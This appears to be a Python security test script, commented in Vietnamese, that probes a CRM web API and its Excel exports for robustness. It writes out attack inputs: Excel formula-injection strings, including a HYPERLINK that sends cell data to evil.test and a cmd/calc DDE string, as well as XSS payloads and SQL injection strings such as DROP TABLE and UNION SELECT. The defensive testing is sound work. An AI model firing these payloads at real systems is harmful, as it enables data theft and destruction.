"""KT: dữ liệu xấu (XSS, công thức Excel, ký tự lạ, quá dài, số âm), nhập Excel hỏng, SQL injection."""
import io, zipfile, json
from khung import *
import openpyxl
chuan_bi()
C = {t: vao(t) for t in ("qt", "sa", "nv1", "nv2", "bgd")}
sa, qt, nv1 = C["sa"], C["qt"], C["nv1"]
ch = sa.get("/api/cau-hinh").json()

print("== A. Công thức Excel (CSV injection) khi XUẤT")
CT = '=HYPERLINK("http://evil.test/?x="&A1,"bấm")'
r = sa.post("/api/khach", json={"ten": CT, "sdt": "0911000001", "dia_chi": "=1+1", "email": "a@b.vn", "ghi_chu": "+cmd|' /C calc'!A0"})
print("   tạo khách tên công thức:", r.status_code, r.text[:100])
kid = r.json().get("id")
sp = sa.post("/api/san-pham", json={"ma": "=cmd", "ten": "@SUM(1+1)", "gia_le": 1000}); print("   sản phẩm:", sp.status_code, sp.text[:100])
def kiem_xlsx(url, ten):
    r = qt.get(url)
    if r.status_code != 200:
        print("  ", ten, r.status_code); return
    wb = openpyxl.load_workbook(io.BytesIO(r.content))
    bad = []
    for ws in wb:
        for row in ws.iter_rows():
            for c in row:
                if c.data_type == "f" or (isinstance(c.value, str) and c.value[:1] in "=+-@" and c.data_type != "s"):
                    bad.append((ws.title, c.coordinate, str(c.value)[:50]))
    kiem(not bad, f"{ten}: không có ô công thức do dữ liệu người dùng nhập", str(bad[:3]))
    # kiểm dạng text hay formula trong xml
    with zipfile.ZipFile(io.BytesIO(r.content)) as z:
        x = "".join(z.read(n).decode("utf8", "ignore") for n in z.namelist() if n.startswith("xl/worksheets/sheet"))
        print("     <f> trong xml:", x.count("<f>"), "| ô chuỗi bắt đầu '=':", x.count(">=HYP"))
kiem_xlsx("/api/khach/xuat", "xuất khách")
kiem_xlsx("/api/san-pham/xuat", "xuất sản phẩm")
kiem_xlsx("/api/bao-cao/san-pham/xuat", "báo cáo sản phẩm")
kiem_xlsx("/api/bao-cao/nhan-vien/xuat", "báo cáo nhân viên")
kiem_xlsx("/api/bao-cao/telesales/xuat", "báo cáo telesales")

print("== B. XSS lưu trong dữ liệu (kiểm API trả đúng chữ, không lọc/không bung) + giới hạn độ dài")
X = '<img src=x onerror=alert(1)><script>alert(1)</script>"\'`&'
r = sa.post("/api/khach", json={"ten": X, "sdt": "0911000002", "dia_chi": X, "ghi_chu": X}); print("   tạo khách XSS", r.status_code)
r = sa.post("/api/khach", json={"ten": "A" * 200000, "sdt": "0911000003"}); print("   tên 200.000 ký tự ->", r.status_code, r.text[:80])
if r.status_code == 200: kiem(False, "tên khách 200.000 ký tự được nhận (không giới hạn độ dài)", f"độ dài lưu={len(r.json().get('ten',''))}")
r = sa.post(f"/api/khach/{kid}/trao-doi", json={"noi_dung": "B" * 3_000_000}); print("   ghi chú 3 triệu ký tự ->", r.status_code, r.text[:80])
if r.status_code == 200: kiem(False, "ghi chú 3 MB được nhận (không giới hạn)", "")
r = sa.post("/api/cong-viec", json={"ten": "C" * 500000, "khach": [kid]}); print("   tên việc 500.000 ký tự ->", r.status_code, r.text[:80])
r = sa.post("/api/khach", json={"ten": "Tên\x00NUL‮ RTL", "sdt": "0911000004"}); print("   ký tự NUL/RTL ->", r.status_code, r.text[:80])

print("== C. SĐT lạ")
for s_ in ("abc", "0911 000 005", "+84911000006", "84911000007", "09110000081234567890", "'; DROP TABLE khach_hang;--", "０９１１０００００９", "+1 (555) 010-9999", "0"*10, "1"*30, ""):
    r = sa.post("/api/khach", json={"ten": "SDT " + s_[:10], "sdt": s_})
    print(f"   sdt={s_[:28]!r:34} -> {r.status_code} {(r.json().get('sdt') if r.status_code==200 else r.json().get('detail'))}")

print("== D. SQL injection ở ô tìm / sắp xếp / lọc")
pay = ["'", "' OR '1'='1", "%", "_", "\\", "'; DROP TABLE khach_hang;--", "%' UNION SELECT 1,2,3--", '"', "\x00"]
for p in pay:
    for url in ("/api/khach", "/api/co-hoi", "/api/cong-viec", "/api/san-pham", "/api/don-hang", "/api/bao-gia", "/api/du-an", "/api/chien-dich", "/api/phieu-thu", "/api/thong-bao"):
        r = sa.get(url, params={"q": p})
        if r.status_code >= 500: kiem(False, f"GET {url[:40]!r} -> {r.status_code}")
for sx in ("moi; DROP TABLE khach_hang", "ten) UNION SELECT", "1", "-ten", "ma_kh desc, (select 1)", "x" * 500):
    for url in ("/api/khach", "/api/san-pham", "/api/don-hang", "/api/co-hoi", "/api/chien-dich", "/api/bao-gia"):
        r = sa.get(url, params={"sap_xep": sx})
        if r.status_code >= 500: kiem(False, f"{url}?sap_xep={sx[:20]!r} -> {r.status_code}")
r = sa.get("/api/khach?trang=-5&so_dong=999999999"); print("   trang=-5, so_dong=999999999 ->", r.status_code, len(r.text))
r = sa.get("/api/khach?trang=abc"); print("   trang=abc ->", r.status_code)
r = sa.get("/api/khach?so_dong=0"); print("   so_dong=0 ->", r.status_code)
r = sa.get("/api/khach?so_dong=-1"); print("   so_dong=-1 ->", r.status_code, len(r.text))
r = sa.get("/api/cong-viec?so_dong=1000000"); print("   cv so_dong=1e6 ->", r.status_code, len(r.text))
# bộ lọc nâng cao dk
dks = [json.dumps([{"truong": "ten", "phep": "chua", "gia_tri": "'; --"}]), json.dumps([{"truong": "mat_khau", "phep": "chua", "gia_tri": "a"}]),
       json.dumps([{"truong": "ten", "phep": "khong_co_phep", "gia_tri": "a"}]), "khong phai json", json.dumps({"x": 1}), json.dumps([[[[]]]]), json.dumps([{"truong": "ten"}]*500),
       json.dumps([{"truong": "phu_trach_id", "phep": "bang", "gia_tri": {"a": 1}}]), json.dumps([{"truong": "ngay_sinh", "phep": "tu", "gia_tri": "khong-phai-ngay"}])]
for d in dks:
    r = sa.get("/api/khach", params={"dk": d}); print(f"   dk={d[:50]!r:55} -> {r.status_code}")
    if r.status_code >= 500: kiem(False, f"bộ lọc nâng cao lỗi 500: {d[:50]}")
print("== E. Ngày / số lạ")
for body in ({"ten": "x", "ngay_sinh": "31/02/2020"}, {"ten": "x", "ngay_sinh": "9999-99-99"}, {"ten": "x", "ngay_sinh": "2999-01-01"}, {"ten": "x", "ngay_sinh": 5}):
    body["sdt"] = "09112" + str(abs(hash(str(body))) % 10**5).zfill(5)
    r = sa.post("/api/khach", json=body); print("  ", body.get("ngay_sinh"), "->", r.status_code, r.text[:80])
    if r.status_code >= 500: kiem(False, f"ngày sinh {body.get('ngay_sinh')} gây 500")
for body in ({"tu": "abc"}, {"tu": "2026-13-45"}, {"den": "9999-12-31"}):
    for u in ("/api/bao-cao/telesales", "/api/bao-cao/nhan-vien", "/api/bao-cao/san-pham", "/api/co-hoi", "/api/don-hang", "/api/cong-viec/lich", "/api/phieu-thu"):
        r = sa.get(u, params=body)
        if r.status_code >= 500: kiem(False, f"{u} {body} -> {r.status_code}", r.text[:60])
tong_ket()
